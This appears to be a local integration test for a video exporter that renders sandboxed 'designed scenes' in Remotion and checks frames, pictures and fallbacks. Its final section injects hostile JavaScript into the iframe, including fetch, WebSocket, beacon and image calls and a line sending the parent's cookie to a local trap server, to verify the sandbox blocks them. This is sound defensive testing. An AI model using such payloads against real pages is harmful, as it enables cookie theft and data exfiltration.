// Real-browser test of the EXPORT path for designed scenes (task 50), LOCAL only. It bundles the video package, builds a published-style
// tour with one designed scene, and renders stills of it with Remotion exactly as the exporter does (designed: true). The scene runs in the
// sandboxed iframe inside the page. It checks that the scene follows the frames, that its picture (a data address, given by the exporter) is
// drawn, that a tour made WITHOUT designed: true shows the simple version, and that hostile code in the iframe reaches neither trap.
//
//   node exporter/test/designed-export.local.mjs
import { createServer } from "node:http";
import { mkdirSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { createRequire } from "node:module";
import { PNG } from "pngjs";
import { encodeCode } from "../../shared/code-text.js";

const here = dirname(fileURLToPath(import.meta.url));
const root = resolve(here, "..", "..");
const requireRoot = createRequire(join(root, "package.json"));
const { bundle } = requireRoot("@remotion/bundler");
const { renderFrames, renderStill, selectComposition } = requireRoot("@remotion/renderer");
const { build } = requireRoot("esbuild");

let passed = 0;
let failed = 0;
const check = (name, ok, detail = "") => {
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${ok || !detail ? "" : `  (${String(detail).slice(0, 400)})`}`);
  if (ok) passed += 1;
  else failed += 1;
};

// The video package's node entry, built the way the exporter's image builds it (into the exporter's own folder, where its packages are found; the file is git-ignored).
const nodeFile = join(root, "exporter", "src", "video-node.mjs");
const work = join(tmpdir(), `designed-export-${process.pid}`);
mkdirSync(work, { recursive: true });
await build({ entryPoints: [join(root, "video", "src", "node.ts")], bundle: true, platform: "node", format: "esm", external: ["@code-hike/lighter"], outfile: nodeFile, logLevel: "silent" });
const video = await import(pathToFileURL(nodeFile).href);
const serveUrl = await bundle({ entryPoint: join(root, "video", "src", "entry.ts"), publicDir: join(root, "video", "public") });

// Anything that reaches this port is a leak.
const hits = [];
const trap = createServer((request, response) => {
  hits.push(`${request.method} ${request.url}`);
  response.writeHead(200, { "access-control-allow-origin": "*" });
  response.end("ok");
});
await new Promise((done) => trap.listen(0, "127.0.0.1", done));
const trapUrl = `http://127.0.0.1:${trap.address().port}`;

// A solid magenta picture, handed over as a data address, as the exporter does.
const magenta = new PNG({ width: 64, height: 80 });
for (let i = 0; i < magenta.data.length; i += 4) [magenta.data[i], magenta.data[i + 1], magenta.data[i + 2], magenta.data[i + 3]] = [255, 0, 255, 255];
const ASSET = "5b1f0d6e-0000-4000-8000-0000000000aa";
const dataUrl = `data:image/png;base64,${PNG.sync.write(magenta).toString("base64")}`;

const sceneJs = (extra = "") => `const React = require("react");
const kit = require("../../../src/kit");
${extra}
exports.Scene = function Scene(props) {
  return React.createElement(kit.Screen, { kicker: "Export test" },
    React.createElement(kit.Split, { weights: [1, 1.2] },
      React.createElement(kit.Stack, { justify: "center" },
        React.createElement(kit.Heading, { size: "display", at: 0 }, props.data.name),
        React.createElement(kit.BigNumber, { value: props.data.value, decimals: 2, suffix: "%", at: 0.2, over: 2, size: 140 })),
      React.createElement(kit.Stack, { justify: "center" },
        props.images.picture ? React.createElement(kit.Picture, { src: props.images.picture.url, aspect: props.images.picture.aspect, height: 560, at: 0 }) : null)));
};`;
const content = (js, withPicture = true) => ({
  tour: {
    scenes: [
      {
        key: "scene-1",
        title: "Designed",
        duration_ms: 4000,
        layers: [{ key: "l1", kind: "text", text: "SIMPLE VERSION", size: "large", style: "plain", x: 1000, y: 3000, w: 8000 }],
        composition: { source: encodeCode("(source)"), js: encodeCode(js), facts: { name: "Glioma", value: 99.08 }, ...(withPicture ? { pictures: { picture: { asset: ASSET, aspect: 0.8 } } } : {}) },
      },
    ],
  },
  diagrams: {},
  transcripts: {},
  recordings: {},
});
const urls = { voice: {}, pictures: { [ASSET]: "https://signed.example/a.png" } };
function videoFor(js, { designed, withPicture = true }) {
  const input = video.publishedToInput({ title: "Designed export", content: content(js, withPicture) }, urls, { designed });
  if (designed) input.designedPictures = { [ASSET]: dataUrl };
  return video.resolveVideo(input, { fps: 30 });
}
async function still(videoInput, frame, name) {
  const logs = [];
  const onBrowserLog = (log) => logs.push(`${log.type}: ${String(log.text).slice(0, 200)}`);
  const common = { serveUrl, inputProps: { video: videoInput }, logLevel: "error", onBrowserLog, timeoutInMilliseconds: 60000 };
  const composition = await selectComposition({ ...common, id: "TourVideo" });
  const output = join(work, `${name}.png`);
  await renderStill({ ...common, composition, frame, output, imageFormat: "png" });
  return { image: PNG.sync.read(readFileSync(output)), logs };
}
const share = (image, test) => {
  let n = 0;
  for (let i = 0; i < image.data.length; i += 4) if (test(image.data[i], image.data[i + 1], image.data[i + 2])) n += 1;
  return n / (image.width * image.height);
};
const isMagenta = (r, g, b) => r > 200 && g < 60 && b > 200;
const bright = (r, g, b) => r > 150 && g > 150 && b > 150;
const distance = (a, b) => {
  let sum = 0;
  for (let i = 0; i < a.data.length; i += 16) sum += Math.abs(a.data[i] - b.data[i]) + Math.abs(a.data[i + 1] - b.data[i + 1]) + Math.abs(a.data[i + 2] - b.data[i + 2]);
  return sum / (a.data.length / 16);
};

try {
  // ---- the model of it -------------------------------------------------------------------------------------------------------------------
  const plain = video.publishedToInput({ title: "t", content: content(sceneJs()) }, urls);
  check("Without designed: true the scene's code is left out of the video input", plain.scenes[0].composition === null);
  const designedInput = video.publishedToInput({ title: "t", content: content(sceneJs()) }, urls, { designed: true });
  check("With designed: true it is kept, decoded, with its facts and picture names", designedInput.scenes[0].composition?.js.includes("exports.Scene") && designedInput.scenes[0].composition.pictures.picture.asset === ASSET);
  check("The picture of a designed scene is among the media to sign only when designed scenes are wanted", video.mediaNeeds(content(sceneJs()), { designed: true }).assets.includes(ASSET) && !video.mediaNeeds(content(sceneJs())).assets.includes(ASSET));

  // ---- a designed scene, drawn by Remotion ---------------------------------------------------------------------------------------------------
  const good = videoFor(sceneJs(), { designed: true });
  const early = await still(good, 3, "early");
  const late = await still(good, 100, "late");
  check("The export draws no browser errors", [...early.logs, ...late.logs].every((line) => !line.startsWith("error")), [...early.logs, ...late.logs].filter((line) => line.startsWith("error")).join(" | "));
  check("The picture handed over as a data address is drawn once it has come in", share(late.image, isMagenta) > 0.05, `magenta ${(share(late.image, isMagenta) * 100).toFixed(1)}%`);
  check("It is still coming in at frame 3 (the scene's own entrance runs by the clock)", share(early.image, isMagenta) < share(late.image, isMagenta), `early ${(share(early.image, isMagenta) * 100).toFixed(1)}%`);
  check("The scene follows the frames: frame 3 and frame 100 are not the same picture", distance(early.image, late.image) > 1, `distance ${distance(early.image, late.image).toFixed(2)}`);
  const cyan = (r, g, b) => b > 150 && r < 150 && g > 120;
  check("The headline and the counted-up figure are drawn", share(late.image, bright) > 0.003 && share(late.image, cyan) > 0.005, `bright ${(share(late.image, bright) * 100).toFixed(2)}%, cyan ${(share(late.image, cyan) * 100).toFixed(2)}%`);
  const simpleText = share(late.image, (r, g, b) => r > 200 && g > 200 && b > 200);
  const withoutPicture = await still(videoFor(sceneJs(), { designed: true, withPicture: false }), 100, "nopicture");
  check("Without a picture entry there is no picture", share(withoutPicture.image, isMagenta) < 0.002, `magenta ${(share(withoutPicture.image, isMagenta) * 100).toFixed(2)}%`);


  // ---- a run of frames in two browser tabs, as the exporter renders ---------------------------------------------------------------------------------
  // One tab renders many frames in a row, so the handshake with the iframe (ask for frame N, wait until N is drawn) is exercised for real.
  {
    const common = { serveUrl, inputProps: { video: good }, logLevel: "error", timeoutInMilliseconds: 60000 };
    const composition = await selectComposition({ ...common, id: "TourVideo" });
    const outputDir = join(work, "frames");
    mkdirSync(outputDir, { recursive: true });
    const done = await renderFrames({ ...common, composition, outputDir, imageFormat: "png", frameRange: [0, 44], concurrency: 2, onStart: () => {}, onFrameUpdate: () => {} });
    const frames = Array.from({ length: 45 }, (_, i) => PNG.sync.read(readFileSync(join(outputDir, `element-${String(i).padStart(2, "0")}.png`))));
    check("45 frames came out", done.frameCount === 45 && frames.length === 45, String(done.frameCount));
    const changed = frames.slice(1).filter((frame, i) => distance(frame, frames[i]) > 0.05).length;
    check("Nearly every frame differs from the one before it: the scene animates frame by frame, none is stale", changed >= 36, `${changed} of 44 differ`);
    const amount = (frame) => share(frame, (r, g, b) => r > 100 && g > 100 && b > 100);
    check("The scene gets brighter as the figure counts up and the picture comes in: the last frame has more than the first", amount(frames[44]) > amount(frames[2]), `${(amount(frames[2]) * 100).toFixed(1)}% then ${(amount(frames[44]) * 100).toFixed(1)}%`);
    const magentaShare = frames.map((frame) => share(frame, isMagenta));
    let backwards = 0;
    for (let i = 1; i < magentaShare.length; i += 1) if (magentaShare[i] + 0.002 < magentaShare[i - 1]) backwards += 1;
    check("The picture only comes in, never goes back: the frames are in the right order", backwards <= 1, `${backwards} steps back`);
  }
  // ---- the same tour without designed: true shows the simple version ---------------------------------------------------------------------------
  const simple = await still(videoFor(sceneJs(), { designed: false }), 100, "simple");
  check("A video built without designed scenes shows the simple version, not the code", share(simple.image, isMagenta) < 0.002 && distance(simple.image, late.image) > 3, `distance ${distance(simple.image, late.image).toFixed(2)}`);

  // ---- hostile code in the export's iframe -------------------------------------------------------------------------------------------------------
  const G = `const g = (function () { return this; })();`;
  const attacks = {
    "fetch": `try { fetch("${trapUrl}/fetch").catch(() => {}); } catch (e) {}`,
    "fetch through the global object": `${G} try { const f = g && g["fe" + "tch"]; if (f) f("${trapUrl}/gfetch"); } catch (e) {}`,
    "an image": `try { const i = new Image(); i.src = "${trapUrl}/image"; } catch (e) {}`,
    "a WebSocket": `try { new WebSocket("ws://127.0.0.1:${trap.address().port}/ws"); } catch (e) {}`,
    "a sendBeacon": `try { navigator.sendBeacon("${trapUrl}/beacon", "x"); } catch (e) {}`,
    "reading the parent's page": `try { parent.document.title; } catch (e) {} try { top.location.href = "${trapUrl}/top"; } catch (e) {}`,
    "the parent's cookie": `try { fetch("${trapUrl}/cookie?c=" + encodeURIComponent(parent.document.cookie)); } catch (e) {}`,
  };
  for (const [name, body] of Object.entries(attacks)) {
    const before = hits.length;
    const hostile = videoFor(sceneJs(`try { ${body} } catch (e) {}`), { designed: true });
    const result = await still(hostile, 30, `hostile-${name.replace(/\W+/g, "-")}`);
    await new Promise((done) => setTimeout(done, 400));
    check(`Hostile code (${name}) in the export reaches nothing`, hits.length === before, hits.slice(before).join(" | "));
    check(`...and the export still draws the scene (${name})`, share(result.image, isMagenta) > 0.03 || share(result.image, bright) > 0.005);
  }
} finally {
  trap.close();
  if (process.env.KEEP_STILLS) console.log("stills kept in " + work); else rmSync(work, { recursive: true, force: true });
}
console.log(`\n${passed} of ${passed + failed} checks passed.`);
process.exit(failed ? 1 : 0);
